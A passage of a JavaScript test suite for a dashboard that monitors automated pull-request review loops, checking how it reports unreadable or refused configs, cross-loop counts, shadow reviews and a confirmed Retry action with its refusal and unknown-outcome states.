  h.queries.loops = h.good({ loops: [{ id: 'widgets', repo: 'acme/widgets' }, UNREADABLE] })
  h.queries.overview = h.good(overview(overviewLoop('widgets'), unreadableOverview('typo')))
  const tree = h.render('page')
  const text = h.text(tree)
  assert.match(text, /Config unreadable/)
  assert.match(text, /typo \(bad json\)/)
  assert.doesNotMatch(text, /No run in any loop is waiting on you/)
  assert.equal(h.options.now.enabled, true)
  assert.match(h.options.now.queryKey.join('/'), /widgets/)
})

test('page: only unreadable loops configured still names them rather than "No loops configured"', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [UNREADABLE] })
  const text = h.text(h.render('page'))
  assert.match(text, /typo \(bad json\)/)
  assert.doesNotMatch(text, /No loops configured/)
})

test('overview responses accept an unreadable loop and reject one that claims counts or a repo', async () => {
  const h = await harness()
  h.render('status')
  h.respond({ loops: [unreadableOverview('typo')], read_at: 1 })
  await h.options.overview.queryFn()
  for (const bad of [{ ...unreadableOverview('typo'), repo: 'a/b' }, { ...unreadableOverview('typo'), available: true },
    { ...unreadableOverview('typo'), reason: 5 }, { ...unreadableOverview('typo'), unreadable: 'yes' }]) {
    h.respond({ loops: [bad], read_at: 1 })
    await assert.rejects(h.options.overview.queryFn(), /Invalid overview/)
  }
})

// #3085: a loop whose file loads while the host refuses its repository (a stray sibling file, or
// duplicate loop files) carries the host's account in ``refused``; the page must say so.
const REFUSED_TEXT = 'ruleset.json — unknown loop file key(s): rules (since 2026-12-14T02:48:00Z, ' +
  '3 event(s) dropped, no notice sent yet). Fix: move the stray file to ~/.hermes/backups, or run hermes dk doctor --loop widgets'
const REFUSED = { id: 'widgets', repo: 'acme/widgets', unreadable: false, reason: '', refused: REFUSED_TEXT }

test('loops responses accept refused as a string, tolerate its absence, and reject anything else', async () => {
  const h = await harness()
  h.render('page')
  for (const good of [{ loops: [REFUSED] }, { loops: [{ ...REFUSED, refused: '' }] }, { loops: [{ id: 'widgets', repo: 'acme/widgets' }] },
    { loops: [{ ...UNREADABLE, refused: '' }] }]) {
    h.respond(good)
    assert.deepEqual(await h.options.loops.queryFn(), good)
  }
  for (const bad of [{ ...REFUSED, refused: 5 }, { ...REFUSED, refused: null }, { ...REFUSED, refused: ['x'] },
    { ...UNREADABLE, refused: 'x' }]) {
    h.respond({ loops: [bad] })
    await assert.rejects(h.options.loops.queryFn(), /Invalid loops/)
  }
})

test('page: a refused loop shows Config refused with the host reason and fix; a healthy one shows nothing', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [REFUSED] })
  let tree = h.render('page')
  const alert = h.flatten(tree).filter(n => n.props?.role === 'alert')
  assert.equal(alert.length, 1)
  const said = h.text(alert)
  assert.match(said, /^Config refused · widgets/)
  assert.ok(said.includes('ruleset.json — unknown loop file key(s): rules'))
  assert.ok(said.includes('Fix: move the stray file to ~/.hermes/backups, or run hermes dk doctor --loop widgets'))
  assert.match(said, /Every gate for this loop declines/)
  for (const healthy of [{ ...REFUSED, refused: '' }, { id: 'widgets', repo: 'acme/widgets' }]) {
    h.queries.loops = h.good({ loops: [healthy] })
    tree = h.render('page')
    assert.equal(h.flatten(tree).filter(n => n.props?.role === 'alert').length, 0)
    assert.doesNotMatch(h.text(tree), /Config refused/)
  }
})

test('page: the banner follows the selected loop, and the loop list marks the refused one', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [{ id: 'gadgets', repo: 'acme/gadgets', refused: '' }, { ...REFUSED }] })
  let tree = h.render('page')
  assert.doesNotMatch(h.text(tree), /Config refused/)
  const marked = h.buttons(tree).find(b => b.props.children === 'widgets · refused')
  assert.ok(marked, 'the refused loop is marked in the loop list')
  assert.ok(h.buttons(tree).some(b => b.props.children === 'gadgets'))
  marked.props.onClick()
  tree = h.render('page')
  assert.match(h.text(tree), /Config refused · widgets/)
})

test('chip: a refused loop reads config refused beside its counts', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [REFUSED, { id: 'gadgets', repo: 'acme/gadgets', refused: '' }] })
  h.queries.overview = h.good(overview(overviewLoop('widgets'), overviewLoop('gadgets', { counts: { running: 1 } })))
  const text = h.text(h.render('status'))
  assert.match(text, /widgets config refused · idle/)
  assert.match(text, /gadgets 1 running/)
  assert.doesNotMatch(text, /gadgets config refused/)
})

test('chip: a loop with no ledger reads as no ledger, not verified idle', async () => {
  const h = await harness()
  h.queries.overview = h.good(overview(overviewLoop('fixture-loop', { available: false })))
  const text = h.text(h.render('status'))
  assert.match(text, /loop: verified · no ledger/)
  assert.doesNotMatch(text, /idle|verified-empty/)
})

test('chip: a rise in any loop announces once, named, and a reload never announces', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.good(overview(
    overviewLoop('widgets', { counts: { uncertain: 1 } }), overviewLoop('gadgets')))
  h.render('status')
  assert.equal(h.notices.length, 0)                       // the first read records the baseline only
  assert.equal(h.store.get('needsYou:widgets'), 1)
  assert.equal(h.store.get('needsYou:gadgets'), 0)
  h.queries.overview = h.good(overview(
    overviewLoop('widgets', { counts: { uncertain: 1 } }), overviewLoop('gadgets')))
  h.render('status')
  assert.equal(h.notices.length, 0)                       // a reload of the same read is not news
  h.queries.overview = h.good(overview(
    overviewLoop('widgets', { counts: { uncertain: 1 } }), overviewLoop('gadgets', { counts: { uncertain: 4 } })))
  h.render('status')
  assert.equal(h.notices.length, 1)                       // one toast for one rise
  assert.match(h.notices[0].message, /5 run\(s\) need you \(gadgets\)/)
  assert.equal(h.store.get('needsYou:gadgets'), 4)
  assert.equal(h.store.get('needsYou:widgets'), 1)
})

test('chip reports the loop that needs you and the page opens it', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.good(overview(
    overviewLoop('widgets', { counts: { running: 1 } }), overviewLoop('gadgets', { counts: { uncertain: 2 } })))
  const tree = h.render('status')
  h.buttons(tree)[0].props.onClick()
  assert.deepEqual(h.navigations, ['/diaktoros?loop=gadgets'])
  // The page honours the handoff: it selects the reported loop and reads that loop's runs.
  h.render('page')
  assert.equal(h.options.now.queryKey[2], 'gadgets')
})

test('page: the cross-loop needs-you block names each loop and selecting one opens its runs', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.good(overview(
    overviewLoop('widgets', { counts: { uncertain: 1 } }), overviewLoop('gadgets', { counts: { uncertain: 2 } })))
  let tree = h.render('page')
  assert.match(h.text(tree), /Needs you/)
  assert.equal(h.options.now.queryKey[2], 'widgets')      // the first loop by default
  h.buttons(tree).find(n => h.text([n]) === 'gadgets 2 need you').props.onClick()
  tree = h.render('page')
  assert.equal(h.options.now.queryKey[2], 'gadgets')      // the block opened that loop's runs
})

test('page: a handoff to an already-open page moves it to the loop the chip reported', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.good(overview(
    overviewLoop('widgets', { counts: { running: 1 } }), overviewLoop('gadgets')))
  h.render('page')
  assert.equal(h.options.now.queryKey[2], 'widgets')      // the page is already open on this loop
  // The chip writes the handoff and navigates; the open page observes the same cache key, which a
  // real query client notifies its observers about. This is the case the route's query string
  // alone cannot cover.
  h.render('status')
  h.buttons(h.tree())[0].props.onClick()
  h.queries.focus = h.good({ loop: 'gadgets' })
  h.render('page')
  assert.equal(h.options.now.queryKey[2], 'gadgets')
})

test('chip: a configured loop the read did not name is not read, never idle', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.good(overview(overviewLoop('widgets', { counts: { running: 1 } })))
  const text = h.text(h.render('status'))
  assert.match(text, /widgets 1 running · gadgets not read/)
  assert.doesNotMatch(text, /gadgets idle|gadgets verified-empty/)
})

test('page: a single-loop install gets no cross-loop block', async () => {
  const h = await harness()
  h.queries.overview = h.good(overview(overviewLoop('fixture-loop', { counts: { uncertain: 1 } })))
  assert.doesNotMatch(h.text(h.render('page')), /Needs you/)
})

test('page: the drawer is scoped to its loop and closes when the loop changes', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.now = h.good({ runs: [{ pr: 42, seat: 'reviewer', head: 'abcdef0', state: 'waiting', why: 'waiting to retry' }],
    counts: { waiting: 1 }, pacing: {}, available: true })
  h.queries.pr = h.good({ repo: 'acme/widgets', loop: 'widgets', pr: 42, cap: 3, ledger_available: true, stuck: [], turns: [],
    verdicts: {}, rulings: [], breach: null, findings: [], decisions: [], read_at: 1800000000 })
  let tree = h.render('page')
  h.buttons(tree).find(n => h.text([n]).includes('#42')).props.onClick()
  tree = h.render('page')
  assert.match(h.text(tree), /hermes dk explain --pr 42 --loop widgets/)
  h.buttons(tree).find(n => h.text([n]) === 'gadgets').props.onClick()
  tree = h.render('page')
  assert.doesNotMatch(h.text(tree), /hermes dk explain --pr 42/)
})

test('page: the drawer shows shadow reviews beside the real verdict, and none when there are none', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.now = h.good({ runs: [{ pr: 42, seat: 'reviewer', head: 'abcdef0', state: 'waiting', why: 'waiting to retry' }],
    counts: { waiting: 1 }, pacing: {}, available: true })
  const pr = { repo: 'acme/widgets', loop: 'widgets', pr: 42, cap: 3, ledger_available: true, stuck: [], turns: [],
    verdicts: {}, rulings: [], breach: null, findings: [], decisions: [], read_at: 1800000000 }
  h.queries.pr = h.good({ ...pr, shadows: [
    { model: 'grok-4.7', head: 'abcdef0', verdict: 'changes', real: 'approved', agrees: false,
      findings: ['a.py:3: leaks the token'], more: 1, held: '', created: 1 },
    { model: 'grok-4.7', head: '1234567', verdict: 'approved', real: null, agrees: null,
      findings: [], more: 0, held: 'it touches .github/ci.yml', created: 0 }] })
  let tree = h.render('page')
  h.buttons(tree).find(n => h.text([n]).includes('#42')).props.onClick()
  let text = h.text(h.render('page'))
  assert.match(text, /Shadow reviews \(2, recorded, never posted\)/)
  assert.match(text, /would have changes/)
  assert.match(text, /reviewer approved · disagrees/)
  assert.match(text, /a\.py:3: leaks the token/)
  assert.match(text, /… 1 more/)
  assert.match(text, /no real verdict yet/)
  assert.match(text, /Approval left to a person: it touches \.github\/ci\.yml/)
  h.queries.pr = h.good(pr)
  h.render('page')
  text = h.text(h.flatten(h.tree()).filter(node => node.type === 'Dialog'))
  assert.doesNotMatch(text, /Shadow reviews/)
})

test('page: a withheld ruling head reads unknown, never blank', async () => {
  // #1355: the backend withholds a malformed recorded head as ''; the summary must say unknown.
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.now = h.good({ runs: [{ pr: 42, seat: 'reviewer', head: 'abcdef0', state: 'waiting', why: 'waiting to retry' }],
    counts: { waiting: 1 }, pacing: {}, available: true })
  const pr = { repo: 'acme/widgets', loop: 'widgets', pr: 42, cap: 3, ledger_available: true, stuck: [],
    turns: [], turns_total: 0, verdicts: {},
    rulings: [{ verdict: 'ACCEPT', head: '', created: 1800000001 }, { verdict: 'REJECT', head: 'abcdef2', created: 1800000002 }],
    rulings_total: 2, breach: null, findings: [], decisions: [], read_at: 1800000000 }
  h.queries.pr = h.good(pr)
  const tree = h.render('page')
  h.buttons(tree).find(n => h.text([n]).includes('#42')).props.onClick()
  const text = h.text(h.render('page'))
  // The drawer's real queryFn admits the withheld head; it is not rejected as malformed.
  h.respond(pr)
  assert.equal((await h.options.pr.queryFn()).rulings[0].head, '')
  assert.match(text, /Adjudicator rulings: ACCEPT on unknown · REJECT on abcdef2/)
  assert.doesNotMatch(text, /ACCEPT on  ·|ACCEPT on ·/)
})

test('page: the drawer says when its turns and rulings are the newest of more, and only then', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.now = h.good({ runs: [{ pr: 42, seat: 'reviewer', head: 'abcdef0', state: 'waiting', why: 'waiting to retry' }],
    counts: { waiting: 1 }, pacing: {}, available: true })
  const turn = n => ({ seat: 'reviewer', head: 'abcdef' + n, state: 'succeeded', created: 1800000000 + n, updated: 1800000000 + n })
  const ruling = n => ({ verdict: 'V' + n, head: 'abcdef' + n, created: 1800000000 + n })
  const pr = { repo: 'acme/widgets', loop: 'widgets', pr: 42, cap: 3, ledger_available: true, stuck: [],
    turns: [turn(1), turn(2), turn(3)], turns_total: 3, verdicts: {},
    rulings: [ruling(1), ruling(2), ruling(3)], rulings_total: 3,
    breach: null, findings: [], decisions: [], read_at: 1800000000 }
  // Cut: the ledger holds 12 turns and 9 rulings, the view carries the newest three of each.
  h.queries.pr = h.good({ ...pr, turns_total: 12, rulings_total: 9 })
  let tree = h.render('page')
  h.buttons(tree).find(n => h.text([n]).includes('#42')).props.onClick()
  let text = h.text(h.render('page'))
  assert.match(text, /Turns \(newest 3 of 12\)/)
  assert.match(text, /… 9 older turn\(s\) not shown/)
  assert.doesNotMatch(text, /Turns \(3\)/)
  assert.match(text, /Adjudicator rulings \(newest 3 of 9\): V1 on abcdef1 · V2 on abcdef2 · V3 on abcdef3/)
  // Not cut: the plain count and no notice, as before.
  h.queries.pr = h.good(pr)
  text = h.text(h.render('page'))
  assert.match(text, /Turns \(3\)/)
  assert.doesNotMatch(text, /not shown/)
  assert.doesNotMatch(text, /newest/)
  assert.match(text, /Adjudicator rulings: V1 on abcdef1/)
})

test('page: a /now read with no ledger renders unavailable, never nothing-running', async () => {
  const h = await harness()
  h.queries.now = h.good({ repo: 'fixture/repo', runs: [], counts: {}, pacing: {}, available: false })
  const page = h.text(h.render('page'))
  assert.match(page, /unavailable/)
  assert.match(page, /No run ledger available in the last successful backend read. Run counts are unavailable, not zero./)
  assert.doesNotMatch(page, /No active or recent failed runs recorded|idle/)
})

test('overview responses reject malformed loops and a bad read_at before caching', async () => {
  const h = await harness()
  h.render('status')
  const bad = [
    [{ id: '' }],
    [{ id: 'a', repo: 'r' }],
    [{ id: 'a', repo: 'r', available: 'yes', error: false, counts: {}, needs_you: 0 }],
    [{ id: 'a', repo: 'r', available: false, error: false, counts: { uncertain: 1 }, needs_you: 1 }],
    [{ id: 'a', repo: 'r', available: true, error: false, counts: { x: -1 }, needs_you: 0 }]
  ]
  for (const loops of bad) {
    h.respond({ loops, read_at: 1 })
    await assert.rejects(h.options.overview.queryFn(), /Invalid overview/)
  }
  h.respond({ loops: [overviewLoop('a')], read_at: 'x' })
  await assert.rejects(h.options.overview.queryFn(), /Invalid overview/)
  h.respond({ loops: [overviewLoop('a')], read_at: 1 })
  await h.options.overview.queryFn()
})

test('page: the cross-loop block keeps last-good entries on a stale read', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.fail(overview(overviewLoop('widgets'), overviewLoop('gadgets', { counts: { uncertain: 2 } })))
  const text = h.text(h.render('page'))
  assert.match(text, /Needs you/)
  assert.match(text, /gadgets 2 need you/)                       // last-good data kept, not hidden
  assert.match(text, /Across all loops: showing last good data/)
  assert.doesNotMatch(text, /No run in any loop is waiting on you/)
})

test('page: the cross-loop block names broken loops and never claims nothing is waiting', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.good(overview(
    overviewLoop('widgets', { available: false }), overviewLoop('gadgets', { error: true })))
  const text = h.text(h.render('page'))
  assert.match(text, /Could not read: widgets \(no ledger\), gadgets \(read failed\)/)
  assert.doesNotMatch(text, /No run in any loop is waiting on you/)
})

test('page: an unread overview never claims nothing is waiting', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.fail(undefined)
  const text = h.text(h.render('page'))
  assert.match(text, /Across all loops: no verified data available/)
  assert.doesNotMatch(text, /No run in any loop is waiting on you/)
})

// ---- Desktop slice (#371): a checked, confirmed Retry ------------------------------------------
// The backend owns eligibility and the retry itself; the page draws the button from the verdict
// it is given, always confirms, sends the exact target, and shows the backend's own answer.

const HEX = 'a'.repeat(40)
const RETRY_TITLE = 'Re-arm this run — you will be asked to confirm'

function retrying(extra = {}) {
  return { pr: 356, seat: 'reviewer', head: HEX.slice(0, 7), state: 'failed',
    why: 'failed: see explain', retry: { eligible: true, head: HEX, reason: '' }, ...extra }
}

// The counts line is the host's own derivation (stats.now): one per run state, with a held
// waiting run counted as held. Built from the rows so a fixture can never claim a count the
// rows contradict — the page renders "idle" from an empty counts map, not from an empty list.
function stalled(states) {
  const counts = {}
  for (const run of states) {
    const key = run.state === 'waiting' && run.why.startsWith('held:') ? 'held' : run.state
    counts[key] = (counts[key] || 0) + 1
  }
  return { runs: states, counts, pacing: null, available: true }
}

const dialogOf = h => h.flatten(h.tree()).find(node => node.type === 'ConfirmDialog')
const retryButtons = h => h.buttons(h.tree())
  .filter(node => node.type === 'Button' && node.props.title === RETRY_TITLE)

test('page: Retry is drawn only for a row the backend says a retry would re-arm', async () => {
  const h = await harness()
  h.queries.now = h.good(stalled([
    retrying(),
    retrying({ seat: 'fixer', state: 'uncertain',
      retry: { eligible: false, head: HEX, reason: 'run is uncertain (a worker may have written)' } }),
    retrying({ seat: 'fixer', state: 'cancelled', why: 'cancelled before any write — retry re-arms it',
      retry: { eligible: false, head: '', reason: 'unattended fixer pushes are off for fixture/repo' } })
  ]))
  h.render('page')
  const buttons = retryButtons(h)
  assert.equal(buttons.length, 1, 'exactly the retryable row carries the control')
  // The reason a row has no button is the backend's own, never a state the page matched on.
  const badges = h.flatten(h.tree()).filter(node => node.type === 'span' && node.props.title)
  assert.ok(badges.some(node => node.props.title === 'run is uncertain (a worker may have written)'))
  assert.ok(badges.some(node => /unattended fixer pushes are off/.test(node.props.title)))
  // Cancelled rows are listed (a push-policy cancellation is an operator's to recover), not hidden,
  // and the counts line names them instead of calling the loop idle.
  assert.match(h.text(h.tree()), /cancelled before any write — retry re-arms it/)
  assert.match(h.text(h.tree()), /1 cancelled/)
  // The loop never merges, and no control on the page may imply it might: no button does.
  assert.ok(!h.buttons(h.tree()).some(node => /merge/i.test(h.text([node]))), 'no merge affordance')
})

test('page: every click confirms first, and cancel sends nothing', async () => {
  const h = await harness()
  h.queries.now = h.good(stalled([retrying()]))
  h.render('page')
  assert.equal(dialogOf(h), undefined, 'no dialog before a click')
  retryButtons(h)[0].props.onClick()
  const dialog = dialogOf(h)
  assert.ok(dialog, 'the click opens the confirmation')
  // The preview names the real target: loop, PR, seat and head, and the command it equals.
  assert.match(dialog.props.description, /Retry the reviewer on #356 @ aaaaaaa in loop fixture-loop/)
  assert.match(dialog.props.description, /hermes dk retry --loop fixture-loop --pr 356 --seat reviewer/)
  assert.equal(dialog.props.confirmLabel, 'Retry run')
  assert.equal(dialog.props.open, true)
  assert.equal(h.retryCalls.length, 0, 'nothing is sent before the operator confirms')
  dialog.props.onClose()
  assert.equal(dialogOf(h), undefined, 'cancel closes it')
  assert.equal(h.retryCalls.length, 0)
  assert.doesNotMatch(h.text(h.tree()), /Re-armed/)
})

// #3036 review F4: Retry is a write like the hook and action controls, so it waits for current
// discovery too: a failed or in-flight loop re-read, or a read that no longer names the loop.
for (const discovery of ['error', 'reading', 'removed']) {
  test(`page: Retry cannot open or confirm on stale discovery (${discovery})`, async () => {
    const h = await harness()
    h.queries.now = h.good(stalled([retrying()]))
    h.render('page')
    retryButtons(h)[0].props.onClick()
    const confirm = dialogOf(h).props.onConfirm
    if (discovery === 'error') h.queries.loops = h.fail(h.queries.loops.data)
    if (discovery === 'reading') h.queries.loops = { ...h.queries.loops, isFetching: true }
    if (discovery === 'removed') h.queries.loops = h.good({ loops: [{ id: 'other-loop' }] })
    h.render('page')
    // The open dialog sends nothing once discovery is no longer current.
    await assert.rejects(confirm(), /loop list is being read again/)
    assert.equal(h.retryCalls.length, 0)
    dialogOf(h)?.props.onClose()
    // And the row's Retry, still drawn so the row does not jump, cannot open a new one.
    const [button] = retryButtons(h)
    assert.equal(button.props.disabled, true)
    button.props.onClick()
    assert.equal(dialogOf(h), undefined)
    assert.equal(h.retryCalls.length, 0)
  })
}

test('page: confirming posts the exact target, then shows the answer and the state read back', async () => {
  const h = await harness()
  h.queries.now = h.good(stalled([retrying()]))
  h.retryAnswer({ ok: true, loop: 'fixture-loop', pr: 356, seat: 'reviewer', head: HEX, head7: 'aaaaaaa',
    answer: 'reviewer #356 @ aaaaaaa re-armed (was failed) · no private runtime file — the run stays pending until one exists',
    rearmed: [{ seat: 'reviewer', head7: 'aaaaaaa', state: 'failed' }], refused: [],
    worker: 'no private runtime file — the run stays pending until one exists',
    runs: [{ seat: 'reviewer', head7: 'aaaaaaa', state: 'pending' }], read_at: 1800000000 })
  h.render('page')
  retryButtons(h)[0].props.onClick()
  await dialogOf(h).props.onConfirm()
  assert.equal(h.retryCalls.length, 1)
  // The full head the backend would re-arm is what it is asked to confirm — not the 7-char preview.
  assert.deepEqual(JSON.parse(JSON.stringify(h.retryCalls[0])), { method: 'POST',
    body: { loop: 'fixture-loop', pr: 356, seat: 'reviewer', head: HEX } })
  const text = h.text(h.tree())
  assert.match(text, /Re-armed/)
  assert.match(text, /reviewer #356 @ aaaaaaa re-armed \(was failed\)/)
  assert.match(text, /no private runtime file — the run stays pending until one exists/)
  assert.match(text, /now: reviewer pending/, 'the ledger state is read back after the write')
  // The reads that are now out of date are invalidated: the live list, the PR record and the chip.
  const keys = h.calls.filter(call => call && call.queryKey).map(call => call.queryKey.join('/'))
  assert.deepEqual(keys.sort(), ['diaktoros/now/fixture-loop', 'diaktoros/overview',
    'diaktoros/pr/fixture-loop/356'])
})

test('page: a refusal shows the backend reason, keeps the dialog open and invalidates nothing', async () => {
  const h = await harness()
  h.queries.now = h.good(stalled([retrying()]))
  const detail = 'refused: run is uncertain (a worker may have written). A run that may have written ' +
    'is never replayed. Inspect the PR for its external writes'
  h.retryFails(new Error('Error invoking remote method hermes:api: Error: 409: ' +
    JSON.stringify({ detail })))
  h.render('page')
  retryButtons(h)[0].props.onClick()
  await assert.rejects(dialogOf(h).props.onConfirm(), error => error.message === detail)
  const text = h.text(h.tree())
  assert.match(text, /Retry refused/)
  assert.match(text, /HTTP 409 · refused: run is uncertain \(a worker may have written\)/)
  assert.doesNotMatch(text, /Error invoking remote method|hermes:api|PRIVATE_TRANSPORT_SECRET/)
  assert.equal(dialogOf(h).props.open, true, 'the dialog stays open on the host own refusal')
  assert.deepEqual(h.calls.filter(call => call && call.queryKey), [], 'a refusal changes nothing to re-read')
})

test('page: one confirm is one request even when the button is hit twice', async () => {
  const h = await harness()
  h.queries.now = h.good(stalled([retrying()]))
  h.retryAnswer({ ok: true, answer: 'reviewer #356 @ aaaaaaa re-armed (was failed)', head: HEX,
    rearmed: [{ seat: 'reviewer', head7: 'aaaaaaa', state: 'failed' }],
    runs: [{ seat: 'reviewer', head7: 'aaaaaaa', state: 'pending' }] })
  h.render('page')
  retryButtons(h)[0].props.onClick()
  const dialog = dialogOf(h)
  await Promise.all([dialog.props.onConfirm(), dialog.props.onConfirm()])
  assert.equal(h.retryCalls.length, 1, 'the in-flight guard prevents a double submission')
})

test('page: an unverified answer is never shown as a re-arm', async () => {
  const h = await harness()
  h.queries.now = h.good(stalled([retrying()]))
  h.retryAnswer({ ok: true, answer: '', rearmed: [], runs: [] })
  h.render('page')
  retryButtons(h)[0].props.onClick()
  await assert.rejects(dialogOf(h).props.onConfirm())
  const text = h.text(h.tree())
  // A malformed success may still have written: its outcome is unknown, never a refusal (#3037).
  assert.match(text, /Retry outcome unknown/)
  assert.match(text, /The retry answer could not be verified\. Refresh and check the run before trying again/)
  assert.doesNotMatch(text, /Re-armed\b|Retry refused/)
  assert.deepEqual(h.calls.filter(call => call && call.queryKey), [])
})

// #3037: a retry's confirmation and its answer belong to the loop they were opened on.
const REARMED = { ok: true, answer: 'reviewer #356 @ aaaaaaa re-armed (was failed)', head: HEX,
  rearmed: [{ seat: 'reviewer', head7: 'aaaaaaa', state: 'failed' }],
  runs: [{ seat: 'reviewer', head7: 'aaaaaaa', state: 'pending' }] }
const pickLoop = (h, id) => h.buttons(h.tree()).find(n => n.type === 'button' && h.text([n]) === id).props.onClick()
const deferred = () => { let settle; const promise = new Promise((resolve, reject) => { settle = { resolve, reject } }); return { promise, ...settle } }

async function twoLoopPage() {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.now = h.good(stalled([retrying()]))
  h.render('page')
  assert.equal(h.options.now.queryKey[2], 'widgets')
  return h
}

test('page: a widgets answer is not shown under gadgets, and is again back on widgets', async () => {
  const h = await twoLoopPage()
  h.retryAnswer(REARMED)
  retryButtons(h)[0].props.onClick()
  await dialogOf(h).props.onConfirm()
  dialogOf(h).props.onClose()
  assert.match(h.text(h.tree()), /Re-armed/)
  pickLoop(h, 'gadgets')
  assert.equal(h.options.now.queryKey[2], 'gadgets')
  assert.doesNotMatch(h.text(h.tree()), /Re-armed|re-armed \(was failed\)/)
  pickLoop(h, 'widgets')
  assert.match(h.text(h.tree()), /Re-armed reviewer #356 @ aaaaaaa re-armed \(was failed\)/)
})

test('page: switching loops closes an open confirmation, and its stale confirm sends nothing', async () => {
  const h = await twoLoopPage()
  h.retryAnswer(REARMED)
  retryButtons(h)[0].props.onClick()
  const stale = dialogOf(h)
  pickLoop(h, 'gadgets')
  assert.equal(dialogOf(h), undefined, 'the widgets confirmation is gone under gadgets')
  await stale.props.onConfirm()
  assert.equal(h.retryCalls.length, 0, 'a confirmation kept from another loop posts nothing')
  pickLoop(h, 'widgets')
  assert.equal(dialogOf(h), undefined, 'and it does not come back on return')
  assert.doesNotMatch(h.text(h.tree()), /Re-arm/)
  await stale.props.onConfirm()
  assert.equal(h.retryCalls.length, 0, 'nor does it post once its loop is shown again')
})

test('page: a closed or replaced confirmation\'s kept confirm and close act on nothing', async () => {
  const h = await twoLoopPage()
  h.retryAnswer(REARMED)
  retryButtons(h)[0].props.onClick()
  const closed = dialogOf(h)
  closed.props.onClose()
  await closed.props.onConfirm()
  assert.equal(h.retryCalls.length, 0, 'a cancelled dialog posts nothing')
  retryButtons(h)[0].props.onClick()
  const replaced = dialogOf(h)
  retryButtons(h)[0].props.onClick()
  await replaced.props.onConfirm()
  assert.equal(h.retryCalls.length, 0, 'a dialog opened again over it posts nothing')
  replaced.props.onClose()
  assert.ok(dialogOf(h), 'its kept close leaves the dialog opened over it')
  pickLoop(h, 'gadgets')
  pickLoop(h, 'widgets')
  retryButtons(h)[0].props.onClick()
  replaced.props.onClose()
  assert.ok(dialogOf(h), 'also after a switch and return')
  await dialogOf(h).props.onConfirm()
  assert.equal(h.retryCalls.length, 1, 'the open one posts once')
  await dialogOf(h)?.props.onConfirm()
  assert.equal(h.retryCalls.length, 1, 'and a confirmed one is spent')
})

test('page: the chip handoff closes an open confirmation too', async () => {
  const h = await twoLoopPage()
  retryButtons(h)[0].props.onClick()
  assert.ok(dialogOf(h))
  h.queries.focus = h.good({ loop: 'gadgets' })
  h.render('page')
  assert.equal(h.options.now.queryKey[2], 'gadgets')
  assert.equal(dialogOf(h), undefined)
})

test('page: Re-arming shows at once, and a reply landing after a switch stays with its loop', async () => {
  const h = await twoLoopPage()
  const reply = deferred()
  h.retryAnswer(reply.promise)
  retryButtons(h)[0].props.onClick()
  const confirming = dialogOf(h).props.onConfirm()
  assert.match(h.text(h.tree()), /Re-arming… Asking the host to re-arm #356 reviewer/)
  pickLoop(h, 'gadgets')
  assert.doesNotMatch(h.text(h.tree()), /Re-arm/)
  reply.resolve(REARMED)
  await confirming
  assert.equal(h.retryCalls.length, 1)
  assert.deepEqual(JSON.parse(JSON.stringify(h.retryCalls[0].body)),
    { loop: 'widgets', pr: 356, seat: 'reviewer', head: HEX })
  assert.doesNotMatch(h.text(h.tree()), /Re-armed/, 'no widgets answer under gadgets')
  // The reads the write made stale are the written loop's, whatever is on screen now.
  const keys = h.calls.filter(call => call && call.queryKey).map(call => call.queryKey.join('/'))
  assert.deepEqual(keys.sort(), ['diaktoros/now/widgets', 'diaktoros/overview', 'diaktoros/pr/widgets/356'])
  pickLoop(h, 'widgets')
  assert.match(h.text(h.tree()), /Re-armed/)
})

test('page: a late reply does not replace a newer confirmation\'s line', async () => {
  const h = await twoLoopPage()
  const reply = deferred()
  h.retryAnswer(reply.promise)
  retryButtons(h)[0].props.onClick()
  const confirming = dialogOf(h).props.onConfirm()
  dialogOf(h).props.onClose()
  retryButtons(h)[0].props.onClick()        // the operator opens a fresh confirmation
  reply.resolve(REARMED)
  await confirming
  assert.doesNotMatch(h.text(h.tree()), /Re-armed/, 'the older reply is not shown over the new dialog')
  assert.ok(dialogOf(h), 'the newer confirmation is still open')
})

test('page: only the host\'s own refusal reads refused; a dropped reply or a 5xx is unknown', async () => {
  for (const [error, heading, reason] of [
    [new Error('Error invoking remote method hermes:api: Error: 409: ' + JSON.stringify({ detail: 'refused: head moved' })),
      /Retry refused/, /HTTP 409 · refused: head moved/],
    [new Error('Error invoking remote method hermes:api: Error: 404: ' + JSON.stringify({ detail: 'no such run' })),
      /Retry refused/, /HTTP 404 · no such run/],
    [new Error('socket hang up'), /Retry outcome unknown/,
      /The host did not confirm the retry\. Refresh and check the run before trying again/],
    [new Error('Error invoking remote method hermes:api: Error: 502: ' + JSON.stringify({ detail: 'bad gateway' })),
      /Retry outcome unknown/, /HTTP 502 · The host did not confirm the retry\. Refresh and check the run/],
    // Not the host's refusal contract: another 4xx, or a refusal status with no reason.
    [new Error('Error invoking remote method hermes:api: Error: 429: ' + JSON.stringify({ detail: 'rate limited' })),
      /Retry outcome unknown/, /HTTP 429 · The host did not confirm the retry\. Refresh and check the run/],
    [new Error('Error invoking remote method hermes:api: Error: 422: ' + JSON.stringify({ detail: [{ msg: 'x' }] })),
      /Retry outcome unknown/, /HTTP 422 · The host did not confirm the retry/],
    [new Error('Error invoking remote method hermes:api: Error: 409: ' + JSON.stringify({ error: 'no detail' })),
